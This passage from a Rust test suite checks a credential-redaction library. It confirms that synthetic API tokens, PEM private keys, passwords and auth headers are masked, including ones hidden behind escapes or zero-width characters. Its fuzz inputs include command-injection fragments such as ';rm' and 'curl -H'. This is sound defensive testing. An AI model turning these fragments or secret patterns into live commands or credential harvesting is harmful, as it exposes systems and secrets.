                    let key = pick(next(8), &["password", "db_password", "passwd"]);
                    let pad = " ".repeat(1 + next(3));
                    format!("{key}:{br}{pad}{secret}{br}next: ok")
                }
                2 => {
                    let h = pick(
                        next(8),
                        &["X-Api-Key", "authorization", "Proxy-Authorization"],
                    );
                    let scheme = pick(next(8), &["", "Bearer ", "Basic ", "Foo ", "Digest "]);
                    format!("{noise}{br}{h}: {scheme}{secret}")
                }
                3 => {
                    let punct = pick(next(8), &[",", ":", ",x:", ":,"]);
                    let pad = pick(next(8), &["", "=", "=="]);
                    format!("{noise}Authorization: Foo {secret}{punct}{secret}{pad} && echo")
                }
                _ => {
                    let key = pick(next(8), &["password", "client_secret", "access_token"]);
                    let label = pick(next(8), &["auth-param", "x", "auth-header"]);
                    format!("{noise}{key}=[REDACTED:{label}]{secret}")
                }
            };
            for out in [pattern_scrub(&input), scrub_one_line(&input)] {
                assert!(!out.contains("Zq8"), "case {case}: {input:?} -> {out:?}");
            }
        }
    }

    /// chela#66 #67: the new rules read each byte a bounded number of times.
    #[test]
    fn f66_new_shapes_scrub_in_linear_time() {
        use std::time::{Duration, Instant};
        let shapes = [
            ("password: |\n", "  Zq8 line\n"),
            ("password:\n", "  Zq8\n"),
            ("", "password:\n\n"),
            ("", "password: |\n x\n"),
            ("", "x\\nAuthorization: Foo a,b:c "),
            ("", "\\n\\n\\n\\r\\n"),
            ("Authorization: Foo ", "a,b:c"),
            ("", "password=[REDACTED:a]"),
            ("", "Authorization: [REDACTED:a]b "),
            // Review A I1: many block-scalar keys on one line, no break at all.
            ("", "password: |"),
            ("", "token: > # "),
            ("", "api_key: &a | "),
            // Review B M1: a header after an escaped break, over and over.
            ("", "\\nAuthorization: Bearer x"),
            ("", "\\r\\npassword: "),
        ];
        let mut slow = Vec::new();
        for (head, unit) in shapes {
            let time = |bytes: usize| {
                let text = format!("{head}{}", unit.repeat(bytes / unit.len()));
                let start = Instant::now();
                let _ = scrub_one_line(&text);
                let _ = pattern_scrub(&text);
                start.elapsed()
            };
            let best = |bytes: usize| best_of_bounded(|| time(bytes), 3, HANG_BOUND);
            let (small, big) = (best(64 * 1024), best(256 * 1024));
            if big > HANG_BOUND || big > small * 10 + Duration::from_millis(100) {
                slow.push((head, unit, small, big));
            }
            if big > HANG_BOUND {
                break;
            }
        }
        assert_eq!(slow, Vec::new());
    }

    #[test]
    fn whole_text_keeps_visible_spelling() {
        let hidden = Regex::new(HIDDEN).unwrap();
        for s in ["[Mword", "[kword", r"\u2026", r"\u2022"] {
            assert!(!hidden.is_match(s), "{s}");
        }
        for s in [
            "[m ",
            "[K]",
            "[31mword",
            "[2Kword",
            r"\X1B[31m",
            r"\U202E",
            "&ZWJ;",
        ] {
            assert!(hidden.is_match(s), "{s}");
        }
        for s in [r"\x1b", r"\u001b"] {
            assert_eq!(hidden.find(s).unwrap().as_str(), s);
        }
    }

    #[test]
    fn whole_text_respects_vendor_placeholders_and_boundaries() {
        let apply = |source: &str, shown: &str| {
            whole_text(|| withhold_split(source, &|_| shown.into(), &|_, _| vec![], &|_| false))
        };
        for source in [
            format!("{}[31m{}", "ghp_", "x".repeat(24)),
            format!("{}[31m{}", "AKIAIOS", "FODNN7EXAMPLE"),
            format!("{}[31m{}Z", "AKIABC12", "DE34FG56HI78"),
        ] {
            assert_eq!(apply(&source, &source), source);
        }
        for opener in ["sk-ant-", "sk-proj-", "sk-svcacct-", "sk-admin-"] {
            let source = format!("{opener}xx[31m{}", "X".repeat(24));
            assert_eq!(apply(&source, &source), source);
        }
        for opener in ["ghp_", "glpat-", "xoxb-", "AIza", "sk-proj-"] {
            let source = format!("word{opener}K7[31m{}", "q9".repeat(20));
            assert_eq!(apply(&source, &source), "[REDACTED:unaligned]");
        }
        for opener in ["xoxc-", "xoxd-", "xoxe-", "eyJ"] {
            let source = format!(
                "{opener}K7[31m{}.eyJ{}.tail",
                "q9".repeat(10),
                "B8".repeat(8)
            );
            assert_eq!(apply(&source, &source), source);
        }
        let source = format!("{}[31m{}", "AKIABC12", "DE34FG56HI78");
        assert_eq!(apply(&source, &source), "[REDACTED:unaligned]");
        let source = format!("{}[31m{}", "ghp_K7", "q9".repeat(20));
        assert_eq!(apply(&source, "ghp_K7[REDACTED:K]"), "[REDACTED:unaligned]");
        assert_eq!(
            apply(&source, "[REDACTED:github-token]"),
            "[REDACTED:github-token]"
        );
        let prose = "task-abcd[31mefghijklmnopqrstuv";
        assert_eq!(apply(prose, prose), prose);
        let source = format!("{source}_");
        let shown = "[REDACTED:github-token]_";
        assert_eq!(apply(&source, shown), shown);
    }

    #[test]
    fn whole_text_checks_marks_even_when_the_source_has_no_hidden_forms() {
        let shown = "[REDACTED:github-token]\rSynthetic";
        assert_eq!(
            whole_text(|| withhold_split("plain", &|_| shown.into(), &|_, _| vec![], &|_| false)),
            "[REDACTED:unaligned]"
        );
    }

    #[test]
    fn whole_text_keeps_raw_crlf_in_bare_view() {
        let text = "left\r\nright";
        let (view, at) = super::bare(text, Some(&Regex::new(HIDDEN).unwrap()));
        assert_eq!(view, text);
        assert_eq!(at, (0..text.len()).collect::<Vec<_>>());
    }

    #[test]
    fn whole_text_counts_escaped_hidden_forms_but_not_crlf() {
        let hidden = Regex::new(HIDDEN).unwrap();
        let marker = "[REDACTED:github-token]";
        let token = ["Mint", "Birch", "93"].concat();
        for form in [
            r"\u115f", r"\u1160", r"\u3164", r"\uFFA0", r"\x0d", r"\\U000D", r"\r", r"\\r", r"\b",
            r"\f", r"\v", r"\a",
        ] {
            let text = format!("{marker}{}{form}{}", &token[..4], &token[4..]);
            assert!(marker_split_shows(&text, &|_| false, &hidden), "{form:?}");
        }
        for cr in [r"\x0d", r"\\U000D", r"\r", r"\\r"] {
            for lf in [r"\n", r"\x0A", r"\\u000a"] {
                for text in [
                    format!("{marker}{token}{cr}{lf}{token}\u{200b}"),
                    format!("\u{200b}{token}{cr}{lf}{token}{marker}"),
                ] {
                    assert!(!marker_split_shows(&text, &|_| false, &hidden), "{text:?}");
                }
            }
        }
    }

    #[test]
    fn whole_text_counts_only_token_runs_with_hidden_forms() {
        let hidden = Regex::new(HIDDEN).unwrap();
        let marker = "[REDACTED:github-token]";
        let token = ["Cobalt", "Orchid"].concat();
        for separator in [" ", "\t", ".", "\n", "\r\n", "é"] {
            for text in [
                format!("{marker}{token}{separator}\u{200b}{token}"),
                format!("{token}\u{200b}{separator}{token}{marker}"),
            ] {
                assert!(!marker_split_shows(&text, &|_| false, &hidden), "{text:?}");
            }
        }
        assert!(!marker_split_shows(
            &format!("{marker}{token}"),
            &|_| false,
            &hidden
        ));
        assert!(!marker_split_shows(
            &format!("{token}{marker}"),
            &|_| false,
            &hidden
        ));
        for text in [
            format!("{marker}A7-_\u{200b}b2-X"),
            format!("A7-_\u{200b}b2-X{marker}"),
        ] {
            assert!(marker_split_shows(&text, &|_| false, &hidden));
        }
    }

    #[test]
    fn whole_text_ignores_hidden_forms_past_the_far_end_of_a_run() {
        let hidden = Regex::new(HIDDEN).unwrap();
        let marker = "[REDACTED:github-token]";
        for form in ["\x1b[0m", "\\x1b[0m", "\u{200b}", "\\u200b"] {
            for (lead, rest) in [("", ""), ("done ", " done")] {
                let after = format!("{marker}CobaltOrchid{form}{rest}");
                let before = format!("{lead}{form}CobaltOrchid{marker}");
                for text in [after, before] {
                    assert!(!marker_split_shows(&text, &|_| false, &hidden), "{text:?}");
                }
                let after = format!("{marker}{form}CobaltOrchid{rest}");
                let before = format!("{lead}CobaltOrchid{form}{marker}");
                let inside = format!("{marker}CobaltOrchi{form}d{form}{rest}");
                let within = format!("{lead}{form}C{form}obaltOrchid{marker}");
                for text in [after, before, inside, within] {
                    assert!(marker_split_shows(&text, &|_| false, &hidden), "{text:?}");
                }
            }
        }
    }

    #[test]
    fn whole_text_keeps_a_masked_split_value_beside_a_final_or_pem_label() {
        let text = format!("ghp_K7\u{200b}{} done", "q9".repeat(17));
        for (marker, kept) in [
            ("[REDACTED:square-token]", true),
            (PEM_NO_END_MARKER, true),
            ("[REDACTED:never-written]", false),
        ] {
            let shown = format!("{marker} done");
            let out = whole_text(|| {
                withhold_split(&text, &|_| shown.clone(), &|_, _| vec![], &|_| false)
            });
            let want = if kept {
                &*shown
            } else {
                "[REDACTED:unaligned]"
            };
            assert_eq!(out, want, "{marker}");
        }
    }

    #[test]
    fn whole_text_hidden_gate_checks_raw_fillers() {
        let text = format!("ghp_K7\u{115f}{}", "q9".repeat(14));
        assert_eq!(
            whole_text(|| withhold_split(&text, &str::to_owned, &|_, _| vec![], &|_| false)),
            "[REDACTED:unaligned]"
        );
    }

    #[test]
    fn whole_text_recognizes_chelas_final_and_pem_labels() {
        let hidden = Regex::new(HIDDEN).unwrap();
        for marker in [
            "[REDACTED:square-token]",
            "[REDACTED:docker-token]",
            PEM_NO_END_MARKER,
        ] {
            let shown = format!("{marker}Mint\u{200b}Birch93");
            assert!(marker_split_shows(&shown, &|_| false, &hidden), "{marker}");
            assert_eq!(genuine_marker_len(marker, &|_| false), None, "{marker}");
        }
    }

    #[test]
    fn whole_text_scans_many_markers_and_a_long_hidden_run() {
        let hidden = Regex::new(HIDDEN).unwrap();
        let many = "[REDACTED:github-token]\x1b[0mshort\u{200b}";
        for (part, prefix, expected) in [
            (many, "", false),
            ("Cedar73\u{200b}", "[REDACTED:github-token]", true),
        ] {
            let time = |n| {
                let shown = format!("{prefix}{}", part.repeat(n));
                let start = std::time::Instant::now();
                assert_eq!(marker_split_shows(&shown, &|_| false, &hidden), expected);
                start.elapsed()
            };
            let best = |n| best_of_bounded(|| time(n), 3, HANG_BOUND);
            let (small, big) = (best(2_000), best(16_000));
            assert!(
                big <= HANG_BOUND && big < small * 16 + Duration::from_millis(60),
                "{small:?} -> {big:?}"
            );
        }
    }

    #[test]
    fn whole_text_vendor_search_scales_with_a_repeated_prefix() {
        use std::time::Instant;
        let time = |n: usize| {
            let prefix = "ghp_".repeat(n / 4);
            let source = format!("{prefix}[31mZ8w9");
            let shown = format!("{prefix}[REDACTED:K]");
            let start = Instant::now();
            assert_eq!(
                whole_text(
                    || withhold_split(&source, &|_| shown.clone(), &|_, _| vec![], &|_| false)
                ),
                "[REDACTED:unaligned]"
            );
            start.elapsed()
        };
        let best = |n| best_of_bounded(|| time(n), 3, HANG_BOUND);
        let (small, big) = (best(64 * 1024), best(512 * 1024));
        assert!(
            big <= HANG_BOUND && big < small * 16 + Duration::from_millis(60),
            "{small:?} -> {big:?}"
        );
    }

    /// Visible text of a scrub result: its markers dropped.
    fn bare(t: &str) -> String {
        static MARK: OnceLock<Regex> = OnceLock::new();
        MARK.get_or_init(|| Regex::new(r"\[REDACTED:[^\]]*\]").unwrap())
            .replace_all(t, "")
            .into_owned()
    }

    /// `new` shows no byte `main` hides: its visible text is part of main's, in order.
    fn hides_what_main_hides(main: &str, new: &str) -> bool {
        let mut m = bare(main).chars().collect::<Vec<_>>().into_iter();
        bare(new).chars().all(|c| m.any(|d| d == c))
    }

    /// chela#66 round 1 (review B H1, H2): the superset rule, for the one-line sink and the
    /// pattern sink (the redactor's sinks have their own test in chela-context). The new rules
    /// never change the text main's rules read, so a byte main hides stays hidden.
    #[test]
    fn f66r1_the_sinks_hide_every_byte_main_hides() {
        let v = "Zq8Zq8Zq8Zq8Zq8Zq8Zq8";
        let fixed = [
            format!("password: |\n  a\nprivate_key = {v}"),
            format!("password: |\n  line1\nsession_cookie={v}"),
            format!("password: |\n  AAAAAAAA\napi-key=\n  {v}"),
            format!("x\\npassword:\nx-api-key:'abc\\n{v}\"}}"),
            format!("password:\nx-api-key:'abc\nAuthorization: Basic {v}"),
        ];
        for input in &fixed {
            let (main, new) = (main_one_line(input), scrub_one_line(input));
            assert!(
                hides_what_main_hides(&main, &new),
                "{input:?}: {main:?} / {new:?}"
            );
            let (main, new) = (
                only_rules(Only::Main, || pattern_scrub(input)),
                pattern_scrub(input),
            );
            assert!(
                hides_what_main_hides(&main, &new),
                "{input:?}: {main:?} / {new:?}"
            );
        }
        let mut x = 0x9e37_79b9_7f4a_7c15u64;
        let mut next = move |n: usize| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x % n as u64) as usize
        };
        let parts = [
            "password: |",
            "password:",
            "token: >-",
            "api_key: &a |",
            "secret: !!binary |",
            "Authorization: ",
            "x-api-key:",
            "X-Api-Key: ",
            "Bearer ",
            "Foo ",
            "\n",
            "\r\n",
            "\\n",
            "\\r\\n",
            "\t",
            "  ",
            " ",
            "[REDACTED:auth-header]",
            "[REDACTED:x]",
            "\"",
            "'",
            "Zq8Zq8Zq8Zq8Zq8",
            "private_key = ",
            "\r",
            "\u{a0}",
            "\u{c}",
            "\u{b}",
            "\u{2028}",
            "\u{2029}",
            "\u{85}",
            "secret:",
            "credentials:",
            "client_secret : |",
            "-Token=",
            "|",
            ">",
            "session_cookie=",
            "api-key=",
            ",",
            ":",
            "=",
            "a,b:c",
            "tail",
            "password: ",
            "token=",
            ";rm",
            "{\"",
            "curl -H ",
        ];
        for _ in 0..6000 {
            let text: String = (0..1 + next(12))
                .map(|_| parts[next(parts.len())])
                .collect();
            let (main, new) = (main_one_line(&text), scrub_one_line(&text));
            assert!(
                hides_what_main_hides(&main, &new),
                "one_line {text:?}: {main:?} / {new:?}"
            );
            let (main, new) = (
                only_rules(Only::Main, || pattern_scrub(&text)),
                pattern_scrub(&text),
            );
            assert!(
                hides_what_main_hides(&main, &new),
                "pattern {text:?}: {main:?} / {new:?}"
            );
        }
    }

    /// chela#66 round 2 (review A I2): an anchor or a tag before the indicator, and a value on
    /// the next line under any credential key.
    #[test]
    fn f66r1_anchor_tag_and_next_line_under_any_credential_key() {
        let v = "Zq8Zq8Zq8Zq8";
        for input in [
            format!("password: &a |\n  {v}"),
            format!("password: !!binary |\n  {v}"),
            format!("token: &a !t >-\n  {v}\nnext: ok"),
            format!("token:\n  {v}\nnext: ok"),
            format!("api_key:\r\n  {v}"),
            format!("secret:\n{v}"),
            format!("{{\"o\":\"token:\\n  {v}\\nnext: ok\"}}"),
        ] {
            hidden(&input, v);
        }
        stays("token: abc\nnext: ok");
    }

    // ---- chela#404: the credential subset -----------------------------------------------

    /// One synthetic token per subset kind, built at runtime (no literal token in source).
    fn credential_kinds() -> Vec<(String, &'static str)> {
        let a = |n: usize| "J9".repeat(n / 2 + 1)[..n].to_string();
        vec![
            (format!("ghp_{}", a(36)), "github-token"),
            (format!("gho_{}", a(36)), "github-token"),
            (format!("ghu_{}", a(36)), "github-token"),
            (format!("ghs_{}", a(36)), "github-token"),
            (format!("ghr_{}", a(36)), "github-token"),
            (format!("github_pat_{}", a(22)), "github-token"),
            (format!("glpat-{}", a(20)), "gitlab-token"),
            (format!("sk-ant-{}", a(40)), "api-key"),
            (format!("sk-proj-{}", a(40)), "api-key"),
            (format!("sk-{}", a(40)), "api-key"),
            (format!("xoxb-{}", a(24)), "slack-token"),
            (format!("AKIA{}", "Q7".repeat(8)), "aws-key-id"),
            (format!("ASIA{}", "Q7".repeat(8)), "aws-key-id"),
        ]
    }

    #[test]
    fn credential_scrub_masks_every_subset_kind_with_the_engine_label() {
        for (token, label) in credential_kinds() {
            let out = credential_scrub(&format!("before {token} after"));
            assert_eq!(out, format!("before [REDACTED:{label}] after"), "{label}");
        }
    }

    #[test]
    fn credential_scrub_masks_a_pem_block_and_an_unterminated_one() {
        let body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC".repeat(3);
        let whole =
            format!("x\n-----BEGIN RSA PRIVATE KEY-----\n{body}\n-----END RSA PRIVATE KEY-----\ny");
        assert_eq!(credential_scrub(&whole), "x\n[REDACTED:private-key]\ny");
        let open = format!("x\n-----BEGIN PRIVATE KEY-----\n{body}");
        let out = credential_scrub(&open);
        assert_eq!(out, format!("x\n{PEM_NO_END_MARKER}"));
        assert!(!out.contains(&body[..20]), "{out}");
    }

    #[test]
    fn credential_scrub_leaves_the_heuristic_shapes_to_display() {
        // These are masked by `pattern_scrub` for display; the model path keeps them.
        let jwt = format!(
            "eyJ{}.eyJ{}.{}",
            "a".repeat(20),
            "b".repeat(20),
            "c".repeat(20)
        );
        for text in [
            format!("password=hunter2hunter2 {jwt}"),
            "https://user:passw0rd@example.com/x".to_string(),
            "Authorization: Basic dXNlcjpwYXNzd29yZDEyMzQ1Ng==".to_string(),
            "api_key: not-a-credential-shape".to_string(),
        ] {
            assert_eq!(credential_scrub(&text), text);
        }
    }

    #[test]
    fn credential_scrub_glued_back_to_back_and_json_escaped() {
        let kinds = credential_kinds();
        let (g, _) = &kinds[0];
        let (s, _) = &kinds[7];
        assert_eq!(
            credential_scrub(&format!("x={g}")),
            "x=[REDACTED:github-token]"
        );
        let both = credential_scrub(&format!("{g} {s}"));
        assert_eq!(both, "[REDACTED:github-token] [REDACTED:api-key]");
        // Two tokens with no separator are one run (`_` is a token character).
        let glued = credential_scrub(&format!("{g}{g}"));
        assert!(!glued.contains("J9J9J9"), "{glued}");
        // A token inside a JSON string, newline escaped as text.
        let json = format!("{{\"out\":\"line\\n{g}\\nnext\"}}");
        let out = credential_scrub(&json);
        assert!(!out.contains(g.as_str()), "{out}");
        assert!(out.contains("[REDACTED:github-token]"), "{out}");
    }

    #[test]
    fn credential_scrub_keeps_look_alikes_byte_exact() {
        for text in [
            "short sk-abc and sk-learn and task-runner-xyz-with-many-lowercase-words",
            "ghp_short gho_ ghx_0123456789012345678901234567890123456789",
            "git sha 0123456789abcdef0123456789abcdef01234567",
            "uuid 123e4567-e89b-42d3-a456-426614174000",
            "ASIAPACIFICREGIONCODES12345 is a word",
            "base64 dGhpcyBpcyBub3QgYSBzZWNyZXQgdmFsdWUgYXQgYWxs==",
            "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----",
            "",
        ] {
            assert_eq!(credential_scrub(text), text, "{text}");
        }
    }

    #[test]
    fn credential_prefix_tail_finds_a_cut_opener() {
        let cases: [(&str, Option<usize>); 12] = [
            ("out ghp_abcdefghij", Some(4)),
            ("out gh", Some(4)),
            ("out github_pat_AbC", Some(4)),
            ("out sk-ant-abc", Some(4)),
            ("out sk", Some(4)),
            ("out xoxb-12", Some(4)),
            ("out AKIAQ7Q7", Some(4)),
            ("out glpat-abc", Some(4)),
            ("line\n-----BEG", Some(5)),
            ("ordinary output", None),
            ("ends with newline ghp_abc\n", None),
            ("a git sha 0123456789abcdef", None),
        ];
        for (text, want) in cases {
            assert_eq!(credential_prefix_tail(text), want, "{text:?}");
        }
    }

    #[test]
    fn credential_prefix_tail_ignores_a_tail_already_masked_and_long_runs() {
        // A complete token is the scrub's job, not the tail guard's.
        let (token, _) = credential_kinds().remove(0);
        assert_eq!(credential_prefix_tail(&format!("x {token}")), None);
        // A run longer than the scan window is not an opener cut.
        let long = format!("{} {}", "q", "z".repeat(TAIL_SCAN_MAX * 2));
        assert_eq!(credential_prefix_tail(&long), None);
        // Multi-byte text before the tail does not panic the boundary math.
        assert_eq!(credential_prefix_tail("\u{e9}\u{e9}\u{e9} ghp_ab"), Some(7));
    }

    #[test]
    fn credential_scrub_one_mib_benign_stays_fast_and_exact() {
        let line = "fn main() { let x = 0123456789abcdef; // plain source line\n";
        let blob = line.repeat((1 << 20) / line.len());
        let start = std::time::Instant::now();
        let out = credential_scrub(&blob);
        let took = start.elapsed();
        assert_eq!(out, blob);
        eprintln!("credential_scrub 1 MiB benign, no opener: {took:?}");
        assert!(took < SMALL_BOUND, "{took:?}");
        // With one opener present the full engine runs: still bounded, still exact elsewhere.
        let with_token = format!("{blob}{}", credential_kinds().remove(0).0);
        let start = std::time::Instant::now();
        let out = credential_scrub(&with_token);
        eprintln!(
            "credential_scrub 1 MiB benign + one token (full engine): {:?}",
            start.elapsed()
        );
        assert!(start.elapsed() < HANG_BOUND);
        assert!(out.ends_with("[REDACTED:github-token]") && out.starts_with(line));
    }

    // ---- chela#404 round 3: one table, boundaries, bounded PEM ----------------------------

    /// One synthetic token per subset kind (every opener), built at runtime.
    fn r3_kinds() -> Vec<(&'static str, String)> {
        let a = |n: usize| "J9kQ".repeat(n / 4 + 1)[..n].to_string();
        let mut v: Vec<(&'static str, String)> = Vec::new();
        for o in ["ghp_", "gho_", "ghu_", "ghs_", "ghr_"] {
            v.push(("github-token", format!("{o}{}", a(36))));
        }
        v.push(("github-token", format!("github_pat_{}", a(40))));
        for o in ["glpat-", "glptt-", "gldt-", "glrt-"] {
            v.push(("gitlab-token", format!("{o}{}", a(24))));
        }
        for o in [
            "sk-",
            "sk-ant-api03-",
            "sk-proj-",
            "sk-svcacct-",
            "sk-or-v1-",
        ] {
            v.push(("api-key", format!("{o}{}", a(48))));
        }
        for o in [
            "xoxa-", "xoxb-", "xoxc-", "xoxd-", "xoxe-", "xoxo-", "xoxp-", "xoxr-", "xoxs-",
            "xapp-",
        ] {
            v.push(("slack-token", format!("{o}1-{}", a(30))));
        }
        v.push(("aws-key-id", format!("AKIA{}", "Q7".repeat(8))));
        v.push(("aws-key-id", format!("ASIA{}", "Q7".repeat(8))));
        v.push(("google-api-key", format!("AIza{}", a(35))));
        v
    }

    #[test]
    fn r3_every_subset_kind_alone_is_masked_with_no_other_opener_in_the_text() {
        for (label, token) in r3_kinds() {
            let out = credential_scrub(&format!("v = {token}\n"));
            assert_eq!(out, format!("v = [REDACTED:{label}]\n"), "{token}");
        }
        let pem = credential_scrub("-----BEGIN EC PRIVATE KEY-----\nMHcCAQEEIJ9kQJ9kQJ9kQJ9kQJ9k\n-----END EC PRIVATE KEY-----\n");
        assert_eq!(pem, "[REDACTED:private-key]\n");
    }

    #[test]
    fn r3_lower_case_pem_is_masked() {
        let out = credential_scrub("a\n-----begin private key-----\nMHcCAQEEIJ9kQJ9kQJ9kQJ9kQJ9k\n-----end private key-----\nb");
        assert_eq!(out, "a\n[REDACTED:private-key]\nb");
    }

    #[test]
    fn r3_a_standalone_unterminated_pem_masks_to_the_end_and_an_inline_one_masks_its_header() {
        let body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC";
        let text = format!("cat key\n-----BEGIN PRIVATE KEY-----\n{body}{body}\nBuild finished\n");
        assert_eq!(
            credential_scrub(&text),
            format!("cat key\n{PEM_NO_END_MARKER}")
        );
        // Round 7: a source literal is no exception, the header opens a block too.
        let src = "let k = \"-----BEGIN PRIVATE KEY-----\\n\";\nlet next = 1;\nfn main() {}\n";
        assert_eq!(
            credential_scrub(src),
            format!("let k = \"{PEM_NO_END_MARKER}")
        );
    }

    #[test]
    fn r3_word_boundary_keeps_identifiers_flags_and_placeholders_exact() {
        let x36 = "x".repeat(36);
        let keep = [
            "fn weighs_the_total_items_in_cart() {}".to_string(),
            "let laughs_at_the_long_identifier_names = 1;".to_string(),
            "fn the_ghp_helper_function_name_long_enough() {}".to_string(),
            "abcdefghp_helper_function_name_long_enough".to_string(),
            "highs_and_lows_of_the_market_report_summary".to_string(),
            "--sk-learn-pipeline-utilities-extra-long-flag".to_string(),
            ".sk-circle-fade-animation-delay-1 { color: red }".to_string(),
            "id AKIAIOSFODNN7EXAMPLE and ghp_".to_string() + &x36,
            "AKIAXXXXXXXXXXXXXXXX glpat-xxxxxxxxxxxxxxxxxxxx".to_string(),
            "MY_TOKEN_ghp_".to_string() + &"aB3dE5gH7jK9mN1pQ2rS".repeat(2),
        ];
        for text in keep {
            assert_eq!(credential_scrub(&text), text, "{text}");
        }
    }

    #[test]
    fn r3_ansi_json_escape_and_non_ascii_count_as_boundaries() {
        let a = "J9kQ".repeat(16);
        for (before, label, tok) in [
            ("\u{1b}[32m", "api-key", format!("sk-or-v1-{a}")),
            ("a\\t", "api-key", format!("sk-or-v1-{a}")),
            ("a\\n", "github-token", format!("ghp_{a}")),
            ("\u{e9}", "api-key", format!("sk-or-v1-{a}")),
            ("\"", "slack-token", format!("xoxe-1-{a}")),
        ] {
            let out = credential_scrub(&format!("{before}{tok} end"));
            assert_eq!(out, format!("{before}[REDACTED:{label}] end"), "{before:?}");
        }
    }

    #[test]
    fn r3_the_display_engine_is_unchanged_by_the_subset_table() {
        // The wider display list still masks what the model path leaves alone.
        let text = format!("password=hunter2hunter2 xapp-1-{}", "Ab9".repeat(8));
        assert_ne!(pattern_scrub(&text), text);
    }

    /// The test kinds follow the table: a new opener or label with no kind here fails.
    #[test]
    fn r3_the_test_kinds_cover_every_opener_and_label_of_the_table() {
        let kinds = r3_kinds();
        for shape in &SHAPES {
            for opener in shape.openers {
                assert!(
                    kinds
                        .iter()
                        .any(|(l, t)| *l == shape.label && t.starts_with(opener)),
                    "no test kind for {opener}"
                );
            }
        }
        for label in credential_labels() {
            assert!(
                label == "private-key" || kinds.iter().any(|(l, _)| *l == label),
                "{label}"
            );
        }
    }

    // ---- chela#404 round 4: standalone vs inline PEM header, escape boundaries ----------------

    /// A PEM dump as a tool prints it: `before`, the block (prefix on every line), `after`.
    fn r4_pem(
        prefix: &str,
        eol: &str,
        kind: &str,
        hdr: &str,
        lines: usize,
        end: bool,
    ) -> (String, String) {
        let key: String = (0..lines)
            .map(|i| format!("{prefix}MIIEJ9kQ{i:03}{}{eol}", "Zz09".repeat(10)))
            .collect();
        let mut t = format!("build ok{eol}{prefix}-----BEGIN {kind}-----{eol}");
        for h in hdr.lines() {
            t.push_str(&format!("{prefix}{h}{eol}"));
        }
        t.push_str(&key);
        if end {
            t.push_str(&format!("{prefix}-----END {kind}-----{eol}after line{eol}"));
        }
        (t, format!("build ok{eol}{prefix}[REDACTED:private-key]"))
    }

    #[test]
    fn r4_a_standalone_pem_header_masks_to_its_end_whatever_the_body_looks_like() {
        let hdrs = [
            "",
            "Proc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0A1B2C3D\n",
            "Version: GnuPG v2\n",
        ];
        for prefix in ["", "    ", "2026-12-24 INFO ", "> ", "  ", "\t"] {
            for eol in ["\n", "\r\n"] {
                for kind in [
                    "RSA PRIVATE KEY",
                    "PRIVATE KEY",
                    "PGP PRIVATE KEY BLOCK",
                    "OPENSSH PRIVATE KEY",
                ] {
                    for hdr in hdrs {
                        for lines in [1, 3, 150] {
                            for end in [true, false] {
                                let (text, start) = r4_pem(prefix, eol, kind, hdr, lines, end);
                                let out = credential_scrub(&text);
                                let ctx =
                                    format!("{prefix:?} {eol:?} {kind} {hdr:?} {lines} {end}");
                                assert!(!out.contains("MIIEJ9kQ"), "key body visible: {ctx}");
                                assert!(!out.contains("Zz09"), "key body visible: {ctx}");
                                if end {
                                    assert_eq!(
                                        out,
                                        format!("{start}{eol}after line{eol}"),
                                        "{ctx}"
                                    );
                                } else {
                                    let want =
                                        start.replace("[REDACTED:private-key]", PEM_NO_END_MARKER);
                                    assert_eq!(out, want, "{ctx}");
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    #[test]
    fn r4_the_carry_masks_segments_until_the_end_marker_and_not_beyond() {
        let mut inside = PemCarry::Clear;
        let out = [
            "ok\n",
            "-----BEGIN PRIVATE KEY-----\n",
            "MIIEJ9kQ000\n",
            "  MIIEJ9kQ001\n",
            "-----END PRIVATE KEY-----\n",
            "after\n",
        ]
        .map(|seg| credential_scrub_carry(seg, &mut inside))
        .concat();
        assert_eq!(out, "ok\n[REDACTED:private-key]\nafter\n");
        assert_eq!(inside, PemCarry::Clear);
        let mut inside = PemCarry::Clear;
        let open = ["-----BEGIN PRIVATE KEY-----\n", "MIIEJ9kQ000\n"]
            .map(|seg| credential_scrub_carry(seg, &mut inside))
            .concat();
        assert_eq!(open, "[REDACTED:private-key]");
        assert_eq!(
            inside,
            PemCarry::Inside,
            "an unterminated block stays open to the end of the stream"
        );
    }

    #[test]
    fn r4_every_complete_escape_json_unicode_or_url_escape_is_a_boundary() {
        let a = "J9kQ".repeat(16);
        for before in [
            "\x1b[K",
            "\x1b[2K",
            "\x1b[?25l",
            "\x1b[0m",
            "\x1b(B",
            "\x1b]8;;http://x\x07",
            "\x1b]0;title\x1b\\",
            "\\u0022",
            "\\u003c",
            "\\u003D",
            "%3D",
            "%20",
            "%3d",
        ] {
            for (label, tok) in [
                ("github-token", format!("ghp_{a}")),
                ("api-key", format!("sk-or-v1-{a}")),
                ("slack-token", format!("xoxb-1-{a}")),
                ("aws-key-id", format!("AKIA{}", "Q7".repeat(8))),
            ] {
                let out = credential_scrub(&format!("{before}{tok} end"));
                assert_eq!(
                    out,
                    format!("{before}[REDACTED:{label}] end"),
                    "{before:?} {label}"
                );
            }
        }
        // A bare `%` is a non-word character, a boundary on its own.
        assert_eq!(
            credential_scrub(&format!("100%ghp_{}", "J9kQ".repeat(8))),
            "100%[REDACTED:github-token]"
        );
    }

    // ---- chela#404 round 4b: an inline header with no END masks to the end of its string ----

    #[test]
    fn r4b_a_service_account_json_is_masked_full_and_truncated_and_keeps_its_other_fields() {
        let b = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7";
        let head =
            "{\"type\":\"service_account\",\"project_id\":\"p-1\",\"private_key_id\":\"abc123\",";
        let tail = ",\"client_email\":\"svc@p-1.iam.example.com\",\"client_id\":\"42\"}";
        let full = format!("{head}\"private_key\":\"-----BEGIN PRIVATE KEY-----\\n{b}\\n{b}\\n-----END PRIVATE KEY-----\\n\"{tail}");
        assert_eq!(
            credential_scrub(&full),
            format!("{head}\"private_key\":\"[REDACTED:private-key]\\n\"{tail}")
        );
        let cut = format!(
            "{head}\"private_key\":\"-----BEGIN PRIVATE KEY-----\\n{b}\\n{}",
            &b[..20]
        );
        assert_eq!(
            credential_scrub(&cut),
            format!("{head}\"private_key\":\"{PEM_NO_END_MARKER}")
        );
        // No END: the block runs to the end of the text, the closing quote does not stop it.
        let closed = format!("{head}\"private_key\":\"-----BEGIN PRIVATE KEY-----\\n{b}\"{tail}");
